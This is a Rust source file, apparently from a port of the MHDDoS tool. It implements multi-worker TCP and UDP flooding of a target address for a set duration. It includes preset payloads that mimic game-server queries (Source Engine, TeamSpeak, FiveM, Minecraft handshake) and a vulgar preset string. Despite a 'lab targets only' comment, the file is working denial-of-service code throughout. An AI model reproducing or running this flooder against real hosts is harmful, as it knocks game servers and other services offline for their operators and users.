//! Non-raw Layer 4: Tokio `TcpStream` / `UdpSocket` only (no raw sockets, no amplification).
//! Optional named UDP/TCP payloads match legacy MHDDoS `Layer4` presets (lab targets only).
//! Complexity: O(workers × duration × connect/send); UDP is syscall-bound per datagram.

use crate::error::Result;
use crate::stats::FloodStats;
use std::net::SocketAddr;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::Arc;
use std::time::{Duration, Instant};
use tokio::io::AsyncWriteExt;
use tokio::net::{TcpStream, UdpSocket};
use tokio::time::sleep;
use tracing::debug;

/// UDP payload template (legacy `Layer4` names).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum L4UdpPreset {
    #[default]
    /// Pseudorandom fill of length `payload_bytes` (xor worker id).
    Raw,
    /// Valve Source Engine query (UDP).
    Vse,
    /// TeamSpeak 3-style probe (UDP).
    Ts3,
    /// Legacy `MCPE` string (UDP).
    Mcpe,
    /// FiveM / Quake-style `getinfo` (UDP).
    Fivem,
    /// Random token/guid form body (UDP).
    FivemToken,
}

impl L4UdpPreset {
    pub fn from_cli(s: &str) -> Result<Self> {
        match s.to_ascii_lowercase().as_str() {
            "raw" => Ok(Self::Raw),
            "vse" => Ok(Self::Vse),
            "ts3" => Ok(Self::Ts3),
            "mcpe" => Ok(Self::Mcpe),
            "fivem" => Ok(Self::Fivem),
            "fivem-token" | "fivemtoken" => Ok(Self::FivemToken),
            _ => Err(crate::error::MhdosError::BadProxyLine(format!(
                "unknown UDP preset {s}"
            ))),
        }
    }

    fn fixed_payload(self) -> Option<&'static [u8]> {
        match self {
            Self::Raw | Self::FivemToken => None,
            Self::Vse => Some(b"\xff\xff\xff\xffTSource Engine Query\x00"),
            Self::Ts3 => Some(b"\x05\xca\x7f\x16\x9c\x11\xf9\x89\x00\x00\x00\x00\x02"),
            Self::Mcpe => Some(b"atom data ontop my own ass amp/triphent is my dick and balls"),
            Self::Fivem => Some(b"\xff\xff\xff\xffgetinfo xxx\x00\x00\x00"),
        }
    }
}

/// TCP payload template (non-raw).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub enum L4TcpPreset {
    #[default]
    Raw,
    /// Java Edition handshake + status ping (first packets only).
    Minecraft,
}

impl L4TcpPreset {
    pub fn from_cli(s: &str) -> Result<Self> {
        match s.to_ascii_lowercase().as_str() {
            "raw" => Ok(Self::Raw),
            "minecraft" => Ok(Self::Minecraft),
            _ => Err(crate::error::MhdosError::BadProxyLine(format!(
                "unknown TCP preset {s}"
            ))),
        }
    }
}

#[derive(Debug, Clone)]
pub struct L4TcpConfig {
    pub target: SocketAddr,
    pub workers: usize,
    pub duration: Duration,
    pub rpc: u32,
    pub payload_bytes: usize,
    pub preset: L4TcpPreset,
    /// Protocol version for [`L4TcpPreset::Minecraft`] (legacy default ~74).
    pub minecraft_protocol: i32,
}

#[derive(Debug, Clone)]
pub struct L4UdpConfig {
    pub target: SocketAddr,
    pub workers: usize,
    pub duration: Duration,
    pub payload_bytes: usize,
    pub preset: L4UdpPreset,
}

pub async fn run_l4_tcp(
    cfg: L4TcpConfig,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
) -> Result<()> {
    if cfg.workers == 0 {
        return Ok(());
    }
    let cfg = Arc::new(cfg);
    let deadline = Instant::now() + cfg.duration;
    let mut handles = Vec::new();
    for w in 0..cfg.workers {
        let stats = stats.clone();
        let running = running.clone();
        let cfg = cfg.clone();
        handles.push(tokio::spawn(async move {
            tcp_worker(w, cfg, stats, running, deadline).await;
        }));
    }
    for h in handles {
        let _ = h.await;
    }
    running.store(false, Ordering::Relaxed);
    Ok(())
}

async fn tcp_worker(
    id: usize,
    cfg: Arc<L4TcpConfig>,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
    deadline: Instant,
) {
    let raw_payload: Vec<u8> = (0..cfg.payload_bytes.max(1))
        .map(|i| (i ^ id) as u8)
        .collect();
    let rpc = cfg.rpc.max(1);
    while running.load(Ordering::Relaxed) && Instant::now() < deadline {
        match TcpStream::connect(cfg.target).await {
            Ok(mut stream) => {
                for _ in 0..rpc {
                    if !running.load(Ordering::Relaxed) || Instant::now() >= deadline {
                        return;
                    }
                    match cfg.preset {
                        L4TcpPreset::Raw => match stream.write_all(&raw_payload).await {
                            Ok(()) => stats.record_send(raw_payload.len() as u64),
                            Err(e) => {
                                debug!(error = %e, "tcp write");
                                stats.record_error();
                                break;
                            }
                        },
                        L4TcpPreset::Minecraft => {
                            let host = cfg.target.ip().to_string();
                            let hs = minecraft_handshake(
                                &host,
                                cfg.target.port(),
                                cfg.minecraft_protocol,
                            );
                            let ping = minecraft_packet(0, &[]);
                            let n = (hs.len() + ping.len()) as u64;
                            if stream.write_all(&hs).await.is_err() {
                                stats.record_error();
                                break;
                            }
                            match stream.write_all(&ping).await {
                                Ok(()) => stats.record_send(n),
                                Err(e) => {
                                    debug!(error = %e, "tcp write");
                                    stats.record_error();
                                    break;
                                }
                            }
                        }
                    }
                }
            }
            Err(e) => {
                debug!(error = %e, "tcp connect");
                stats.record_error();
                sleep(Duration::from_millis(50)).await;
            }
        }
    }
}

fn mc_varint(mut v: u32) -> Vec<u8> {
    let mut o = Vec::with_capacity(5);
    loop {
        let mut b = (v & 0x7f) as u8;
        v >>= 7;
        if v != 0 {
            b |= 0x80;
        }
        o.push(b);
        if v == 0 {
            break;
        }
    }
    o
}

fn mc_data(parts: &[&[u8]]) -> Vec<u8> {
    let pl: Vec<u8> = parts.iter().flat_map(|p| p.iter().copied()).collect();
    let mut o = mc_varint(pl.len() as u32);
    o.extend(pl);
    o
}

fn minecraft_handshake(hostname: &str, port: u16, protocol: i32) -> Vec<u8> {
    let host = hostname.as_bytes();
    let mut inner = Vec::new();
    inner.extend(mc_varint(0));
    inner.extend(mc_varint(protocol as u32));
    inner.extend(mc_data(&[host]));
    inner.extend(port.to_be_bytes());
    inner.extend(mc_varint(1));
    let mut frame = mc_varint(inner.len() as u32);
    frame.extend(inner);
    frame
}

fn minecraft_packet(packet_id: u32, body: &[u8]) -> Vec<u8> {
    let inner = {
        let mut v = mc_varint(packet_id);
        v.extend_from_slice(body);
        v
    };
    let mut frame = mc_varint(inner.len() as u32);
    frame.extend(inner);
    frame
}

pub async fn run_l4_udp(
    cfg: L4UdpConfig,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
) -> Result<()> {
    if cfg.workers == 0 {
        return Ok(());
    }
    let cfg = Arc::new(cfg);
    let deadline = Instant::now() + cfg.duration;
    let mut handles = Vec::new();
    for w in 0..cfg.workers {
        let stats = stats.clone();
        let running = running.clone();
        let cfg = cfg.clone();
        handles.push(tokio::spawn(async move {
            udp_worker(w, cfg, stats, running, deadline).await;
        }));
    }
    for h in handles {
        let _ = h.await;
    }
    running.store(false, Ordering::Relaxed);
    Ok(())
}

fn fivem_token_payload() -> Vec<u8> {
    const ALNUM: &[u8] = b"abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    let token: String = (0..24)
        .map(|_| ALNUM[fastrand::usize(..ALNUM.len())] as char)
        .collect();
    let guid = fastrand::u64(76561197960265728..76561199999999999);
    format!("token={token}&guid={guid}").into_bytes()
}

async fn udp_worker(
    _id: usize,
    cfg: Arc<L4UdpConfig>,
    stats: Arc<FloodStats>,
    running: Arc<AtomicBool>,
    deadline: Instant,
) {
    let socket = match UdpSocket::bind("0.0.0.0:0").await {
        Ok(s) => s,
        Err(e) => {
            debug!(error = %e, "udp bind");
            return;
        }
    };
    let raw_fill: Vec<u8> = (0..cfg.payload_bytes.max(1))
        .map(|i| (i ^ _id) as u8)
        .collect();
    while running.load(Ordering::Relaxed) && Instant::now() < deadline {
        let payload: std::borrow::Cow<'_, [u8]> = match cfg.preset {
            L4UdpPreset::Raw => std::borrow::Cow::Borrowed(&raw_fill[..]),
            L4UdpPreset::FivemToken => std::borrow::Cow::Owned(fivem_token_payload()),
            p => std::borrow::Cow::Borrowed(p.fixed_payload().expect("non-raw preset")),
        };
        match socket.send_to(&payload, cfg.target).await {
            Ok(sent) => stats.record_send(sent as u64),
            Err(e) => {
                debug!(error = %e, "udp send");
                stats.record_error();
                sleep(Duration::from_millis(10)).await;
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn vse_payload_matches_legacy() {
        let want: &[u8] = b"\xff\xff\xff\xffTSource Engine Query\x00";
        assert_eq!(L4UdpPreset::Vse.fixed_payload().unwrap(), want);
    }

    #[test]
    fn minecraft_handshake_non_empty() {
        let p = minecraft_handshake("127.0.0.1", 25565, 763);
        assert!(p.len() > 10);
    }
}
